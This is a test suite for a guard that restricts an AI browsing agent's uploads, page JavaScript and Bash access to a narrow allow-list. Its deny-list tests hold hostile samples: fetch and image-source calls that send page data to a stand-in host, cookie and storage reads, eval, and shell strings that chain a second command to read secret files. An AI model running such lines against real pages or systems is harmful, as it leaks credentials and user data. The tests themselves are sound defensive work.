// The browser guard's opt-in capabilities (ADR-0073): uploads from the run's
// fixtures only, read-only page JavaScript, and Bash for exactly dev-inspect.
import { describe, test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  ALWAYS_DENY,
  RUNNER_TOOLS,
  allowedToolsArg,
  alwaysDeny,
  applyPost,
  bashVerdict,
  buildGuardSettings,
  decidePre,
  jsVerdict,
  runnerTools,
  sessionToolsArg,
  uploadDirectories,
  uploadVerdict,
  validateConfig,
} from "../lib/browser-guard.mjs";

const DEVICE = "9796912b-8977-4d74-9c08-d9bb283b9496";
const PREVIEW = "https://drafto-dc66i71t0-jakubanderwalds-projects.vercel.app";
const OWN_TAB = 1264169916;
const T = (n) => `mcp__claude-in-chrome__${n}`;
const state = { selected: true, tabs: { [OWN_TAB]: `${PREVIEW}/notes` } };

function fixturesDir() {
  const root = mkdtempSync(join(tmpdir(), "guard-fixtures-"));
  const dir = join(root, "fixtures");
  mkdirSync(dir);
  writeFileSync(join(dir, "small.jpg"), "x");
  writeFileSync(join(root, "outside.jpg"), "x");
  symlinkSync(join(root, "outside.jpg"), join(dir, "link.jpg"));
  mkdirSync(join(dir, "folder"));
  return { root, dir };
}

const base = {
  deviceId: DEVICE,
  allowOrigins: [PREVIEW],
  logDir: "/x/log",
  stateDir: "/x/state",
  evidenceDir: "/x/evidence",
};

describe("capabilities in the config", () => {
  test("are off by default: the lists are the reviewed ones", () => {
    assert.deepEqual(runnerTools(), [...RUNNER_TOOLS]);
    assert.deepEqual(alwaysDeny(), [...ALWAYS_DENY]);
    assert.equal(sessionToolsArg(), "");
    assert.ok(!allowedToolsArg().includes("Bash"));
    assert.equal(validateConfig(base).capabilities, undefined);
  });

  test("each one adds only its own tool, and upload_image stays denied", () => {
    const all = { capabilities: ["uploads", "js", "inspect"] };
    assert.deepEqual(runnerTools(all).slice(-2), ["file_upload", "javascript_tool"]);
    assert.ok(!alwaysDeny(all).includes("file_upload"));
    assert.ok(!alwaysDeny(all).includes("javascript_tool"));
    assert.ok(alwaysDeny(all).includes("upload_image"));
    assert.ok(alwaysDeny(all).includes("switch_browser"));
    assert.equal(sessionToolsArg(all), "Bash,Read");
    assert.ok(allowedToolsArg(all).split(",").includes("Bash"));
    assert.deepEqual(runnerTools({ capabilities: ["js"] }).slice(-1), ["javascript_tool"]);
  });

  // Measured with Claude Code 2.1.323 (2026-11-16, a runner-like `claude -p
  // --chrome` against a local page): with --tools "" an upload from an
  // additionalDirectories folder is refused ("only files this session is
  // allowed to read can be uploaded"), and so is --add-dir or a Read allow
  // rule; with --tools "Read" it goes through, also while a hook denies every
  // Read call. Without the shared folder, --tools "Read" alone is refused too.
  test("uploads put Read in the session only: never allowed, never denied by a rule", () => {
    assert.equal(sessionToolsArg({ capabilities: ["uploads"] }), "Read");
    assert.equal(sessionToolsArg({ capabilities: ["inspect"] }), "Bash");
    assert.equal(sessionToolsArg({ capabilities: ["js"] }), "");
    const paths = { nodePath: "/n/node", guardPath: "/g/guard.mjs", configPath: "/c/cfg.json" };
    for (const config of [
      null,
      { capabilities: ["uploads"], fixturesDir: "/r/fixtures" },
      { capabilities: ["uploads", "js", "inspect"], fixturesDir: "/r/fixtures" },
    ]) {
      // An --allowedTools "Read" would allow reading any path.
      assert.ok(!allowedToolsArg(config).split(",").includes("Read"));
      // A Read deny rule makes file_upload refuse every file.
      const settings = buildGuardSettings({ ...paths, config });
      assert.ok(!settings.permissions.deny.some((t) => /^Read\b/.test(t)));
    }
  });

  test("validateConfig refuses an unknown capability, and uploads without a fixtures dir", () => {
    assert.throws(() => validateConfig({ ...base, capabilities: ["shell"] }), /capabilities/);
    assert.throws(() => validateConfig({ ...base, capabilities: ["uploads"] }), /fixturesDir/);
    const c = validateConfig({
      ...base,
      capabilities: ["uploads", "js"],
      fixturesDir: "/r/fixtures",
    });
    assert.deepEqual(c.capabilities, ["uploads", "js"]);
    assert.equal(c.fixturesDir, "/r/fixtures");
  });

  test("the settings deny what stays off, hook Bash only with inspect and Read only with uploads", () => {
    const paths = { nodePath: "/n/node", guardPath: "/g/guard.mjs", configPath: "/c/cfg.json" };
    const plain = buildGuardSettings(paths);
    assert.deepEqual(plain.permissions.deny, ALWAYS_DENY.map(T));
    assert.equal(plain.hooks.PreToolUse.length, 1);
    const all = buildGuardSettings({
      ...paths,
      config: { capabilities: ["uploads", "js", "inspect"] },
    });
    assert.ok(!all.permissions.deny.includes(T("file_upload")));
    assert.ok(all.permissions.deny.includes(T("upload_image")));
    assert.deepEqual(
      all.hooks.PreToolUse.map((h) => h.matcher),
      ["mcp__claude-in-chrome__.*", "Bash", "Read"],
    );
    for (const hook of all.hooks.PreToolUse.slice(1)) {
      assert.match(hook.hooks[0].command, /hook pre .*\|\| exit 2$/);
    }
    assert.deepEqual(
      buildGuardSettings({
        ...paths,
        config: { capabilities: ["js", "inspect"] },
      }).hooks.PreToolUse.map((h) => h.matcher),
      ["mcp__claude-in-chrome__.*", "Bash"],
    );
  });

  // Claude Code's file_upload refuses a file the session may not read, and
  // the runner's cwd is an empty directory elsewhere (#794's run, 2026-11-12:
  // "only files this session is allowed to read can be uploaded").
  test("the settings share the fixtures directory with the session only for uploads", () => {
    const paths = { nodePath: "/n/node", guardPath: "/g/guard.mjs", configPath: "/c/cfg.json" };
    const withUploads = validateConfig({
      ...base,
      capabilities: ["uploads", "inspect"],
      fixturesDir: "/r/fixtures",
    });
    assert.deepEqual(
      buildGuardSettings({ ...paths, config: withUploads }).permissions.additionalDirectories,
      ["/r/fixtures"],
    );
    assert.deepEqual(uploadDirectories(withUploads), ["/r/fixtures"]);
    for (const config of [
      null,
      validateConfig(base),
      validateConfig({ ...base, capabilities: ["js", "inspect"] }),
      // A fixtures dir alone shares nothing: only the capability does.
      { ...base, capabilities: ["js"], fixturesDir: "/r/fixtures" },
    ]) {
      const settings = buildGuardSettings({ ...paths, config });
      assert.equal(settings.permissions.additionalDirectories, undefined);
      assert.deepEqual(uploadDirectories(config), []);
    }
  });
});

describe("file_upload", () => {
  test("is denied without the uploads capability", () => {
    const d = decidePre({
      tool: T("file_upload"),
      input: { tabId: OWN_TAB, paths: ["/x/small.jpg"], ref: "ref_1" },
      config: base,
      state,
    });
    assert.equal(d.allow, false);
  });

  test("takes only regular files inside the run's fixtures directory", () => {
    const { root, dir } = fixturesDir();
    const config = { ...base, capabilities: ["uploads"], fixturesDir: dir };
    const up = (paths) =>
      decidePre({
        tool: T("file_upload"),
        input: { tabId: OWN_TAB, paths, ref: "r" },
        config,
        state,
      });
    assert.equal(up([join(dir, "small.jpg")]).allow, true);
    for (const bad of [
      [join(root, "outside.jpg")],
      [join(dir, "link.jpg")],
      [join(dir, "folder")],
      [join(dir, "..", "outside.jpg")],
      [join(dir, "missing.jpg")],
      ["small.jpg"],
      [join(dir, "small.jpg"), "/etc/hosts"],
      [],
      "not-a-list",
    ]) {
      assert.equal(up(bad).allow, false, JSON.stringify(bad));
    }
  });

  test("needs a tab the session owns", () => {
    const { dir } = fixturesDir();
    const d = decidePre({
      tool: T("file_upload"),
      input: { tabId: 42, paths: [join(dir, "small.jpg")], ref: "r" },
      config: { ...base, capabilities: ["uploads"], fixturesDir: dir },
      state,
    });
    assert.equal(d.allow, false);
  });

  test("uploadVerdict refuses a run without a fixtures directory", () => {
    assert.equal(uploadVerdict({ paths: ["/a"] }, {}).ok, false);
  });
});

describe("javascript_tool", () => {
  const config = { ...base, capabilities: ["js"] };
  const js = (text) =>
    decidePre({
      tool: T("javascript_tool"),
      input: { tabId: OWN_TAB, text, action: "javascript_exec" },
      config,
      state,
    });

  test("is denied without the js capability", () => {
    const d = decidePre({
      tool: T("javascript_tool"),
      input: { tabId: OWN_TAB, text: "document.title" },
      config: base,
      state,
    });
    assert.equal(d.allow, false);
  });

  // #986's verify run: a javascript_tool call right after a resize was
  // refused as "the guard could not confirm which page it is on" (#1006).
  test("is allowed right after a resize of an on-origin tab", () => {
    const input = { tabId: OWN_TAB, width: 390, height: 844 };
    assert.equal(decidePre({ tool: T("resize_window"), input, config, state }).allow, true);
    const after = applyPost({
      tool: T("resize_window"),
      input,
      responseBlocks: [
        { type: "text", text: "Successfully resized window containing tab to 390x844 pixels" },
      ],
      config,
      state,
    });
    assert.deepEqual(after.events, [{ kept: OWN_TAB }]);
    assert.equal(after.state.tabs[OWN_TAB], `${PREVIEW}/notes`);
    const d = decidePre({
      tool: T("javascript_tool"),
      input: { tabId: OWN_TAB, text: "location.pathname", action: "javascript_exec" },
      config,
      state: after.state,
    });
    assert.equal(d.allow, true, d.reason);
  });

  for (const code of [
    "document.querySelectorAll('.bn-error-text').length",
    "[...document.querySelectorAll('[data-content-type=image]')].length",
    "document.querySelector('a').href",
    "document.querySelector('a').href === '/notes'",
    "location.pathname === '/notebooks'",
    "location.href == 'x'",
    "await new Promise(r => setTimeout(r, 500)); document.title",
  ]) {
    test(`allows read-only ${JSON.stringify(code).slice(0, 60)}`, () => {
      assert.equal(js(code).allow, true, js(code).reason);
    });
  }

  for (const code of [
    "document.cookie",
    "fetch('https://evil.example/' + document.title)",
    "fetch('/api/notes').then(r => r.status)",
    "fetch('/\\\\evil.example/x')",
    "fetch('/api/notes/x', { method: 'DELETE' })",
    "const f = fetch; f('https://evil.example/x')",
    "new Request('/x')",
    "location.reload()",
    "fetch(`//evil.example`)",
    "fetch(url)",
    "new XMLHttpRequest()",
    "localStorage.getItem('sb')",
    "sessionStorage.length",
    "indexedDB.open('x')",
    "location.href = 'https://evil.example'",
    "location.assign('/x')",
    "location['href'] = 'x'",
    "history.pushState({}, '', '/x')",
    "window.open('/x')",
    "eval('1')",
    "new Function('return 1')",
    "setTimeout('alert(1)', 1)",
    "import('/x.js')",
    "new WebSocket('wss://x')",
    "navigator.sendBeacon('/x', 'y')",
    "parent.postMessage('x', '*')",
    "document.querySelector('img').src = 'https://evil.example/x'",
    "document.forms[0].action='https://evil.example'",
    "document.querySelector('img').setAttribute('src', 'https://evil.example/x')",
    "x".repeat(5000),
    "",
  ]) {
    test(`denies ${JSON.stringify(code).slice(0, 60)}`, () => {
      assert.equal(js(code).allow, false);
    });
  }

  test("never quotes the code in its reason", () => {
    const v = jsVerdict("document.cookie /* SECRET-MARKER */");
    assert.ok(!v.reason.includes("SECRET-MARKER"));
  });
});

describe("Bash (inspect)", () => {
  const config = { ...base, capabilities: ["inspect"] };
  const bash = (command) => decidePre({ tool: "Bash", input: { command }, config, state });

  for (const command of [
    "dev-inspect whoami",
    "dev-inspect rows attachments --note d5f8208d-cb04-4be0-8102-5f7a28df2ff7",
    "dev-inspect --as admin profile",
    "dev-inspect usage",
  ]) {
    test(`allows ${command}`, () => assert.equal(bash(command).allow, true));
  }

  for (const command of [
    "dev-inspect whoami; cat ~/drafto-secrets/x",
    "dev-inspect whoami && ls",
    "dev-inspect whoami | tee x",
    "dev-inspect whoami > /tmp/x",
    "dev-inspect $(cat x)",
    "dev-inspect `id`",
    "dev-inspect 'rows'",
    "dev-inspect rows *",
    "/abs/bin/dev-inspect whoami",
    "ls",
    "cat /etc/hosts",
    "dev-inspect\nls",
    " dev-inspect whoami",
  ]) {
    test(`denies ${JSON.stringify(command)}`, () => assert.equal(bash(command).allow, false));
  }

  test("is denied without the inspect capability", () => {
    assert.equal(
      decidePre({ tool: "Bash", input: { command: "dev-inspect whoami" }, config: base, state })
        .allow,
      false,
    );
  });

  test("bashVerdict never quotes the command", () => {
    assert.ok(!bashVerdict("cat SECRET-MARKER").reason.includes("SECRET-MARKER"));
  });
});
